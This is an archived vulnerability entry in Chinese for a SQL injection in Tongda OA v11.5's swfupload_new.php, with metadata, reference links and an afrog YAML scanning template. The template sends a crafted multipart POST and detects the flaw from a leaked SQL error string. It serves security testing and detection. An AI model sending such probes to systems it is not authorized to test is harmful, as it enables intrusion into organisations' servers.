---
title: 'tongda-swfupload-new-sql-inject: 通达OA v11.5 swfupload_new.php SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 通达
product: 通达OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-swfupload-new-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/G9ELjeWNbrB2buiGjOpZ2dz3HWBMAwd14gZ3OKWqiJjUToYive2V3ZmP5UDdWiytP1jBag21uMx62gq3ZYAw2KyB7ZQoWMvRuI3wOFNNo72Y6BS2slBdqQLQeQsSF-lsX6gk
references:
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20swfupload_new.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E9%80%9A%E8%BE%BEoa/%E9%80%9A%E8%BE%BEoa%2011.5%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://www.cnblogs.com/0day-li/p/13558172.html
- https://shadu.baidu.com/article/1130
- https://blog.csdn.net/weixin_46801402/article/details/127629091
- https://www.cnblogs.com/yuzly/p/13608532.html
- https://github.com/ax1sX/SecurityList/blob/main/Other_OA/%E9%80%9A%E8%BE%BEOA.md
---

# tongda-swfupload-new-sql-inject: 通达OA v11.5 swfupload_new.php SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/G9ELjeWNbrB2buiGjOpZ2dz3HWBMAwd14gZ3OKWqiJjUToYive2V3ZmP5UDdWiytP1jBag21uMx62gq3ZYAw2KyB7ZQoWMvRuI3wOFNNo72Y6BS2slBdqQLQeQsSF-lsX6gk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：通达OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

通达OA v11.5 swfupload_new.php 文件存在SQL注入漏洞，攻击者通过漏洞可获取服务器敏感信息app="TDXK-通达OA"

## PoC

```yaml
id: tongda-swfupload-new-sql-inject

info:
  name: 通达OA v11.5 swfupload_new.php SQL注入漏洞
  author: zan8in
  severity: high 
  verified: true
  description: |
    通达OA v11.5 swfupload_new.php 文件存在SQL注入漏洞，攻击者通过漏洞可获取服务器敏感信息
    app="TDXK-通达OA"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20swfupload_new.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html

set:
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /general/file_folder/swfupload_new.php
      headers:
        Content-Type: multipart/form-data; boundary=----------WebKitFormBoundary{{rboundary}}
      body: "\
        ------------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name=\"ATTACHMENT_ID\"\r\n\
        \r\n\
        1\r\n\
        ------------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"ATTACHMENT_NAME\"\r\n\
        \r\n\
        1\r\n\
        ------------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"FILE_SORT\"\r\n\
        \r\n\
        2\r\n\
        ------------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"SORT_ID\"\r\n\
        \r\n\
        ------------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'insert into FILE_CONTENT(')
expression: r0()
```

独立文件：[`pocs/2025/2025_tongda-swfupload-new-sql-inject-通达oa-v11-5-swfupload-new-php-sql注入漏洞.yaml`](../../pocs/2025/2025_tongda-swfupload-new-sql-inject-通达oa-v11-5-swfupload-new-php-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-swfupload-new-sql-inject.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20swfupload_new.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E9%80%9A%E8%BE%BEoa/%E9%80%9A%E8%BE%BEoa%2011.5%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://www.cnblogs.com/0day-li/p/13558172.html
- https://shadu.baidu.com/article/1130
- https://blog.csdn.net/weixin_46801402/article/details/127629091
- https://www.cnblogs.com/yuzly/p/13608532.html
- https://github.com/ax1sX/SecurityList/blob/main/Other_OA/%E9%80%9A%E8%BE%BEOA.md
